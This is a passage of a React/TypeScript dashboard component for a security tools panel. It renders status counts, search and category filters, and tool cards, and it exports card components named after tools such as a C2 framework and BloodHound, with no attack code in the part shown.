            <Button size="sm" className="gap-2 bg-gradient-to-r from-purple-600 to-blue-600">
              <Plus className="h-4 w-4" />
              Add Tool
            </Button>
          </div>
        </div>

        {/* Status Overview Bar */}
        <div className="grid grid-cols-2 md:grid-cols-4 gap-3">
          <div className="glass-card-dark p-3 rounded-xl flex items-center gap-3">
            <div className="p-2 rounded-lg bg-gradient-to-br from-blue-500 to-cyan-500">
              <Shield className="h-4 w-4 text-white" />
            </div>
            <div>
              <p className="text-xl font-bold">{stats.total}</p>
              <p className="text-xs text-muted-foreground">Total Tools</p>
            </div>
          </div>
          
          <div className="glass-card-dark p-3 rounded-xl flex items-center gap-3">
            <div className="p-2 rounded-lg bg-gradient-to-br from-emerald-500 to-green-500">
              <CheckCircle2 className="h-4 w-4 text-white" />
            </div>
            <div>
              <p className="text-xl font-bold text-emerald-400">{stats.online}</p>
              <p className="text-xs text-muted-foreground">Online</p>
            </div>
          </div>
          
          <div className="glass-card-dark p-3 rounded-xl flex items-center gap-3">
            <div className="p-2 rounded-lg bg-gradient-to-br from-blue-500 to-indigo-500">
              <Activity className="h-4 w-4 text-white" />
            </div>
            <div>
              <p className="text-xl font-bold text-blue-400">{stats.running}</p>
              <p className="text-xs text-muted-foreground">Running</p>
            </div>
          </div>
          
          <div className="glass-card-dark p-3 rounded-xl flex items-center gap-3">
            <div className="p-2 rounded-lg bg-gradient-to-br from-gray-500 to-gray-600">
              <XCircle className="h-4 w-4 text-white" />
            </div>
            <div>
              <p className="text-xl font-bold text-gray-400">{stats.offline}</p>
              <p className="text-xs text-muted-foreground">Offline</p>
            </div>
          </div>
        </div>

        {/* Filters */}
        {showFilters && (
          <div className="flex flex-col sm:flex-row gap-3">
            {/* Search */}
            <div className="relative flex-1">
              <Search className="absolute left-3 top-1/2 -translate-y-1/2 h-4 w-4 text-muted-foreground" />
              <Input
                placeholder="Search tools by name, feature, or description..."
                value={searchQuery}
                onChange={(e) => setSearchQuery(e.target.value)}
                className="pl-10"
              />
            </div>
            
            {/* Category Tabs */}
            <Tabs value={categoryFilter} onValueChange={(v) => setCategoryFilter(v as ToolCategory | 'all')}>
              <TabsList className="h-9">
                <TabsTrigger value="all" className="text-xs">All ({stats.total})</TabsTrigger>
                <TabsTrigger value="offense" className="text-xs hidden sm:inline-flex">Offense</TabsTrigger>
                <TabsTrigger value="defense" className="text-xs hidden sm:inline-flex">Defense</TabsTrigger>
                <TabsTrigger value="intelligence" className="text-xs">Intel</TabsTrigger>
                <TabsTrigger value="analysis" className="text-xs hidden md:inline-flex">Analysis</TabsTrigger>
                <TabsTrigger value="scanner" className="text-xs hidden md:inline-flex">Scanner</TabsTrigger>
              </TabsList>
            </Tabs>
            
            {/* Offline Toggle */}
            <label className="flex items-center gap-2 px-3 py-2 rounded-lg bg-black/20 border border-white/10 cursor-pointer">
              <Switch 
                checked={showOfflineOnly} 
                onCheckedChange={setShowOfflineOnly}
              />
              <span className="text-xs whitespace-nowrap">Offline Only</span>
            </label>
          </div>
        )}
      </div>

      {/* ================================================================== */}
      {/* TOOL CARDS GRID */}
      {/* ================================================================== */}
      {filteredTools.length === 0 ? (
        <div className="text-center py-16">
          <ShieldOff className="h-12 w-12 mx-auto mb-4 text-muted-foreground" />
          <h3 className="text-lg font-semibold mb-2">No tools found</h3>
          <p className="text-sm text-muted-foreground">
            Try adjusting your search or filter criteria
          </p>
        </div>
      ) : (
        <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-3 2xl:grid-cols-4 gap-4">
          {filteredTools.map(renderToolCard)}
        </div>
      )}

      {/* ================================================================== */}
      {/* FOOTER */}
      {/* ================================================================== */}
      <div className="glass-card-dark p-4 rounded-xl">
        <div className="flex flex-col sm:flex-row items-center justify-between gap-4">
          <div className="flex items-center gap-4 text-xs text-muted-foreground">
            <span>P0 Tools Dashboard v1.0</span>
            <Separator orientation="vertical" className="h-4" />
            <span>Last sync: Just now</span>
          </div>
          
          {/* Tool Status Indicators */}
          <div className="flex items-center gap-3 flex-wrap justify-center">
            {P0_TOOLS.map((tool) => (
              <TooltipWrapper key={tool.id} content={`${tool.name} (${tool.status})`}>
                <div className={`flex items-center gap-1.5 px-2 py-1 rounded-full ${getStatusColor(tool.status)} bg-black/30`}>
                  <tool.icon className="h-3 w-3" />
                  <div className={`h-1.5 w-1.5 rounded-full ${
                    tool.status === 'online' ? 'bg-emerald-400' :
                    tool.status === 'running' ? 'bg-blue-400 animate-pulse' :
                    'bg-gray-500'
                  }`} />
                </div>
              </TooltipWrapper>
            ))}
          </div>
        </div>
      </div>
    </div>
  );
};

// ============================================================================
// HELPER: TOOLTIP WRAPPER
// ============================================================================

interface TooltipWrapperProps {
  children: React.ReactNode;
  content: string;
}

const TooltipWrapper: React.FC<TooltipWrapperProps> = ({ children, content }) => {
  const [show, setShow] = useState(false);
  
  return (
    <div 
      className="relative"
      onMouseEnter={() => setShow(true)}
      onMouseLeave={() => setShow(false)}
    >
      {children}
      {show && (
        <div className="absolute bottom-full left-1/2 -translate-x-1/2 mb-2 px-2 py-1 rounded bg-popover text-popover-foreground text-xs whitespace-nowrap z-50 shadow-lg">
          {content}
          <div className="absolute top-full left-1/2 -translate-x-1/2 -mt-1 border-4 border-transparent border-t-popover" />
        </div>
      )}
    </div>
  );
};

// ============================================================================
// EXPORTS
// ============================================================================

// Individual exports for standalone usage
export {
  JWTOAuthTesterCard,
  OSINTFrameworkCard,
  C2FrameworkCard,
  MobileScannerCard,
  IaCScannerCard,
  MalwareSandboxCard,
  BloodHoundCard,
  SIEMEngineCard,
  PCAPAnalyzerCard,
  StatusIndicator,
  SeverityBadge,
};

// Default export
export default P0ToolsDashboard;
